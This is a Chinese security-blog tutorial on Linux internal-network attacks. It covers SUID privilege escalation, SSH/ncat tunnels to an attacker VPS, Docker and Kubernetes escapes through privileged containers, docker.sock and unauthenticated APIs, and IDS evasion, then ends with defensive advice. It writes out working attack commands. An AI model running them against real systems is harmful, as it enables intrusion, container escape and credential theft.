原文地址：http://mp.weixin.qq.com/s?__biz=Mzg5NDgzNjU4Mw==&mid=2247491101&idx=1&sn=944017c9cdd0a3faa0261473498626f3&chksm=c018d415f76f5d03fe79bb2c363cb04efb27253a8fd095f9145b7524b6539fb7692a7777b2df

# 17 Linux内网渗透全链路：提权、隧道到容器与K8s 逃逸

公众号：菜鸟学安全 | 作者：炫彩之星 | 发布时间：2026-12-04 08:30

![封面图](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_01.jpg)


![](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_02.png)

上篇讲的是 Windows 域渗透，这篇把视角换到 Linux。很多人觉得内网渗透就是打域，其实不然——除了传统的信息收集和弱口令，Linux 侧同样有很多可玩性。

Linux 在服务器市场的占有率远比 Windows 大，加上业务大规模上云、容器化部署，Linux 攻击早就是蓝军的必备技能。

这篇以攻击视角把 Linux 内网渗透拆成八块：提权、隧道、反弹 shell、登录态、云安全（Docker 与 K8s）、IDS 绕过、工具化。每块都给了具体命令和实测截图。

写它是为了以攻促防——知道每一块怎么被打穿，才知道防护该补在哪。文中技术只限技术交流，切勿用于非法用途。

## 一、提权：Linux 的路子不一样

Linux 不像 Windows 那样有一堆现成的提权 EXP，不会动不动就冒出「烂土豆」系列，所以提权常常是难点。核心思路不是等漏洞，而是找配置问题。

**1. 内核漏洞提权（脏牛 CVE-2016-5195）。** 这个漏洞影响 2007 到 2016 年间长达九年发布的 Linux 系统，通过条件竞争拿到 root。

这次的环境：

![脏牛漏洞实验环境](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_03.png)

根目录下有个 `test.txt`：

![根目录下的 test.txt](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_04.png)

普通用户只能读、不能改：

![普通用户无写权限](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_05.png)

用 EXP 成功写入这个只读文件：

![EXP 成功写入只读文件](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_06.png)

漏洞的 POC 集合：`github.com/dirtycow/dirtycow.github.io/wiki/PoCs`。

说句实话：我不太喜欢用这类 EXP，包括 Windows 上的溢出类漏洞——它们有可能直接把系统打崩，客户环境和敏感系统要慎用。

常见疑问：

• **Q：为什么我执行以后会卡死？**

• **A：** 换成反弹方式，用交互式 / 半交互式的方法执行。

**2. 文件权限配置不当提权。** 场景很典型：某个进程以 root 启动，但它执行的文件普通用户能改。用 pspy 就能发现——这个工具普通用户权限即可监听进程信息，原理是循环遍历 `/proc` 拿进程参数：

![pspy 监控进程](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_07.png)

不过如果系统设置了 hidepid，pspy 就会失效：

```
mount -o remount,rw,hidepid=2 /proc
```

失效后它什么输出都没有，或者只有一串问号：

![hidepid 下无输出](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_08.png)

![hidepid 下只有问号](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_09.png)

下面演示的是没设 hidepid 的情况。

先造一个场景：写一个 while 循环，让 root 持续执行 `/tmp/1.sh`。当我们拿到普通用户权限时，pspy 能监控到 root 在反复跑这个脚本：

![pspy 监控到 root 持续执行脚本](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_10.png)

看这个文件的内容和权限——当前用户居然有读写权限：

![脚本文件对普通用户可写](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_11.png)

那就替换内容试试，看它会不会以 root 身份执行我们的命令：

![替换脚本内容](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_12.png)

结果直接以 root 执行了自定义命令，提权成功：

![以 root 权限执行自定义命令](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_13.png)

**3. SUID 提权。** 程序需要高权限运行、但用户没有高权限时，可以给文件设 SUID，让它以**文件所有者**的权限运行。

`/tmp/test` 下有个文件：

![测试文件](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_14.png)

正常执行结果：

![正常执行](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_15.png)

给它加上 SUID 再执行：

```
chmod +s ./test
```

![设置 SUID](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_16.png)

![SUID 执行结果](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_17.png)

结果还是当前用户，为什么？

因为高版本 Linux 的 bash 有个保护：启动时如果 Effective UID 与 Real UID 不同、又没加 `-p` 参数，bash 会把 Effective UID 还原成 Real UID。也就是说，光有 S 位、不加 `-p`，最终仍是当前用户权限。

解决办法是用 `setuid` 让 EUID 和 RUID 一致：

```
#include<stdlib.h>
main()
{
    setuid(0);
    system("whoami > /tmp/test.txt");
}
```

![setuid 提权成功](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_18.png)

找服务器上被设了 SUID 的程序：

```
find / -perm -u=s -type f 2>/dev/null
```

![查找 SUID 程序](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_19.png)

几个常见的 SUID 程序提权方式：

```
# nmap
nmap --interactive
!sh

# find
find . -type f -exec /bin/bash \;

# awk
awk 'BEGIN {system("/bin/bash")}'

# strace
strace -o/dev/null /bin/bash
```

## 二、隧道：把内网接出来

Linux 上自带和第三方工具都能开隧道，用来建 socks 连接、做端口转发。

**1. SSH。** 三个典型场景。

场景 a：控制 A 机器，用 socks 代理进 A 所在内网：

```
ssh -qTfnN -D 1111 root@AIP
```

输入 A 的密码后，本地用 proxychains 连本机 1111 的 socks5，即可代理 A 的网络。

场景 b：控制 A、B，A 能访问 B 且能出网，B 能访问 C 但不能出网，A 不能访问 C——在 A 上执行：

```
ssh -CNfg -L 2121:CIP:21 root@BIP
```

访问 A 的 2121 即访问 C 的 21。

场景 c：控制 A，A 能访问 B——在 A 上执行：

```
ssh -CNfg -R 2121:BIP:21 root@hackervps
```

访问黑客 VPS 的 2121 即访问 B 的 21。

**2. nc / ncat。** 服务端监听：

```
ncat --sh-exec "ncat 127.0.0.1 22" -l 80 --keep-open
```

客户端连服务端的 80 端口即可 SSH：

```
ssh root@serverip -p 80
```

**3. portmap。** 服务端执行：

```
portmap -m 1 -p1 80 -h2 127.0.0.1 -p2 22
```

客户端同样连 80 端口 SSH。

**4. portfw。** 服务端执行：

```
tcpfwd 0.0.0.0:443 127.0.0.1:22
```

客户端连 443 端口 SSH。

## 三、反弹 Shell：八种语言一条命

Linux 上自带命令和工具都能弹 shell，下面 `yourip` 是攻击者监听的 IP，`yourport` 是监听端口。

![bash 反弹](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_20.png)

![netcat 反弹](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_21.png)

![php 反弹](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_22.png)

![perl 反弹](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_23.png)

![python 反弹](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_24.png)

![ruby 反弹](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_25.png)

![telnet 反弹](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_26.png)

**openssl 加密反弹。** 流量加密，避过设备检测。服务端先生成证书：

![生成证书](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_27.png)

服务端监听：

![openssl 监听](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_28.png)

受控端执行：

![受控端反弹](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_29.png)

**完全交互式 shell。** 普通反弹 shell 按 Ctrl+C 就断了，要拿到完全交互式的 shell，attack 端先起监听：

![attack 端监听](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_30.png)

victim 端执行：

![victim 端执行](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_31.png)

这样就拿到了完全交互的 shell，Ctrl+C 也不会退出：

![Ctrl+C 不再退出](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_32.png)

## 四、登录态：从流量里捞 Cookie

现在越来越多系统接入 SSO、零信任，用户体验是好了，风险也跟着来：单点故障怎么办？更实际的是——如果我们拿下其中一台可信服务器的权限，那些没做隔离的站点，是不是也等于被顺手拿下？

**1. tcpdump 抓包。** tcpdump 是网络抓包工具。在 SSO / 零信任场景里，可以用它抓用户的登录态、Cookie 等敏感信息，再拿这些信息去登录其他未做隔离的站点。

抓 HTTP 数据包的命令示例：

![tcpdump 抓取 HTTP](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_33.png)

**2. 改网站文件。** 除了抓包，还能在网站本身动手脚。比如站点是 PHP 的，往配置文件里插一段恶意代码，用户访问时 Cookie 就被记下来了：

![PHP 配置文件中插入取 Cookie 的代码](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_34.png)

## 五、云安全：容器与 K8s

业务上云、容器化部署带来便利，也带来对应的风险：未授权访问、命令执行等。

**6.1 Docker。**

**判断是否在 Docker 环境。** 几个信号综合看：

• 进程数很少，比如少于 10：

![进程数很少](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_35.png)

• 常见命令缺失，比如没有 `wget`：

![没有 wget 命令](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_36.png)

• 存在 `/.dockerenv` 文件：

![存在 /.dockerenv](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_37.png)

• `/proc/1/cgroup` 里包含 `docker` 字符：

![cgroup 中包含 docker](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_38.png)

**逃逸：从容器到宿主机。**

**特权容器。** 容器以特权模式启动时，Docker 允许它访问宿主机上的所有设备。遇到 `docker run --privileged` 起的容器，直接把宿主机磁盘挂进来就能逃逸，改计划任务、改文件都行：

```
fdisk -l | grep /dev/vda1
mkdir /test
mount /dev/vda1 /test
chroot /test
```

![特权容器挂载宿主机磁盘](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_39.png)

**Docker Socket。**`/var/run/docker.sock` 是 Docker 守护进程默认监听的 Unix 域套接字，容器内的进程可以通过它和 Docker daemon 通信：

![docker.sock](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_40.png)

如果攻击者可控的容器挂载了这个文件，同样能逃逸。先创建一个特权测试容器：

![创建特权测试容器](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_41.png)

假设我们控制了上述容器，并发现它挂载了 `docker.sock`：

![发现挂载了 docker.sock](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_42.png)

那就可以通过它创建一个特权容器，把宿主机根目录挂进去：

![通过 docker.sock 创建特权容器](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_43.png)

逃逸成功：

![逃逸成功](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_44.png)

**脏牛。** 用前面提权章节的脏牛漏洞也能达到逃逸目的，不再重复演示。POC：`github.com/scumjr/dirtycow-vdso`。

**Docker Remote API 未授权访问。** Docker 默认端口 2375，这个 Remote API 一旦对外未授权开放，就能直接 getshell。

先测未授权：

```
curl http://host:2375/containers/json    # 获取所有 images 列表
docker -H tcp://host:2375 ps             # 获取运行中的容器
```

getshell 的过程：

```
docker -H tcp://host:2375 images         # 获取镜像

# 用镜像创建容器，把宿主机根目录挂到容器 /mnt
docker -H tcp://host:2375 run -it -v /:/mnt/ <image_id> /bin/bash

docker -H tcp://host:2375 ps             # 没自动进入容器时，查 CONTAINER ID
docker -H tcp://host:2375 exec -it <CONTAINER_ID> sh
```

默认情况下在容器里只能看到容器自己的进程：

![容器内只能看到自己的进程](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_45.png)

进到挂载目录、切换根目录后，就能看到宿主机进程：

```
chroot /mnt sh
```

![chroot 后看到宿主机进程](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_46.png)

这等于把宿主机根目录挂进了容器，又回到前面「挂载逃逸」那套手法了。

**6.2 Kubernetes。** K8s 简单理解就是自动化部署、管理容器的框架。

**API Server 攻击。** 拿到 admin token 就能操作 API Server 控制整个集群：

![API Server 操作集群](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_47.png)

也可以把 token 放进 `~/.kube/config`，再用命令行工具操作：

![放入 kube config 后用 kubectl](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_48.png)

**kubelet 10250 端口。** 10250 是 kubelet API 的 HTTPS 端口，提供 pod 和 node 信息。对外开放时，可以拿公开 API 取敏感信息，甚至执行命令：

```
curl -k https://host:10250/pods
```

![kubelet /pods 返回信息](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_49.png)

根据拿到的信息在容器里执行命令：

![在容器中执行命令](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_50.png)

返回的是一个 websocket 地址，连上去就能拿到命令结果：

![websocket 连接获取结果](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_51.png)

有了 admin token，也能用这个端口在 pod 里执行命令：

![用 admin token 在 pod 中执行](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_52.png)

**etcd 2379 端口。** etcd 存着整个 K8s 集群的数据，能访问这个端口，就能拿到集群里的敏感信息——K8s secrets、admin token、AKID 全在里面。

## 六、绕过 IDS：别让流量暴露自己

这里说的 IDS 包括 HIDS（主机侧）和 NIDS（网络侧）。

**HIDS。** 核心是绕开服务器上的 agent。业务机器默认都装了 agent，这些 agent 常常 hook `execve` 来判断执行的命令是否恶意。几个思路：

• 滞空 `LD_PRELOAD`，绕过用户态 hook，busybox 同理

• 用代码执行命令，不走 shell

• 用 ptrace 做日志混淆

• 关闭或致盲 agent 的通信

**NIDS。** 核心是绕过网络设备做扫描。内网里常用 nmap 探测，但 nmap 自带特征很容易被设备识别拦截，所以要改：

改 `nselib/http.lua`，把 nmap 字样删掉：

![修改 nselib/http.lua 去掉特征](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_53.png)

改 `tcpip.cc` 里的 Windows 窗口大小：

![修改 tcpip.cc 的窗口大小](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_54.png)

也可以用 IPv6 绕过设备。

还能用 curl 做简单探测——curl 能拿到 banner 信息：

![curl 探测 banner](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_55.png)

## 七、工具化：命令都没了怎么办

拿下跳板机、堡垒机这类服务器时，上面可用的命令少得可怜，连 `whoami` 都没有。这时候就需要自己编一些小工具来完成指定动作，比如取文件（curl）、反弹 shell：

![自写小工具](17_Linux内网渗透全链路：提权、隧道到容器与K8s_逃逸_img_56.png)

## 写在最后

八块内容其实指向同一个能力：**在不被发现的前提下快速拿到目标权限**。Linux 提权靠的不是等 EXP，而是找「root 执行、普通用户可写」这类配置错误；隧道和反弹 shell 解决的是「够不着」；登录态是把 SSO 的信任链变成攻击面；云安全部分的关键词只有三个——特权、挂载、未授权。

防护上按块对号入座：

• **提权**：及时打内核补丁、定期清理不必要的 SUID 文件、`/proc` 开 hidepid、脚本权限收紧

• **登录态**：内部流量一律加密，SSO 站点之间做隔离，Cookie 加 SameSite / HttpOnly

• **容器**：禁止 `--privileged`、不挂 `docker.sock`、不把宿主机目录挂进容器

• **云组件**：2375 / 10250 / 2379 绝不对外暴露，K8s 开 RBAC 并轮换 token

• **检测**：盯异常子进程、可疑的 `/proc` 遍历、非预期的外联连接

内网渗透博大精深，本系列也只是抛砖引玉。文中技术信息只限技术交流，切勿用于非法用途，欢迎探讨交流，不足之处敬请批评指正。
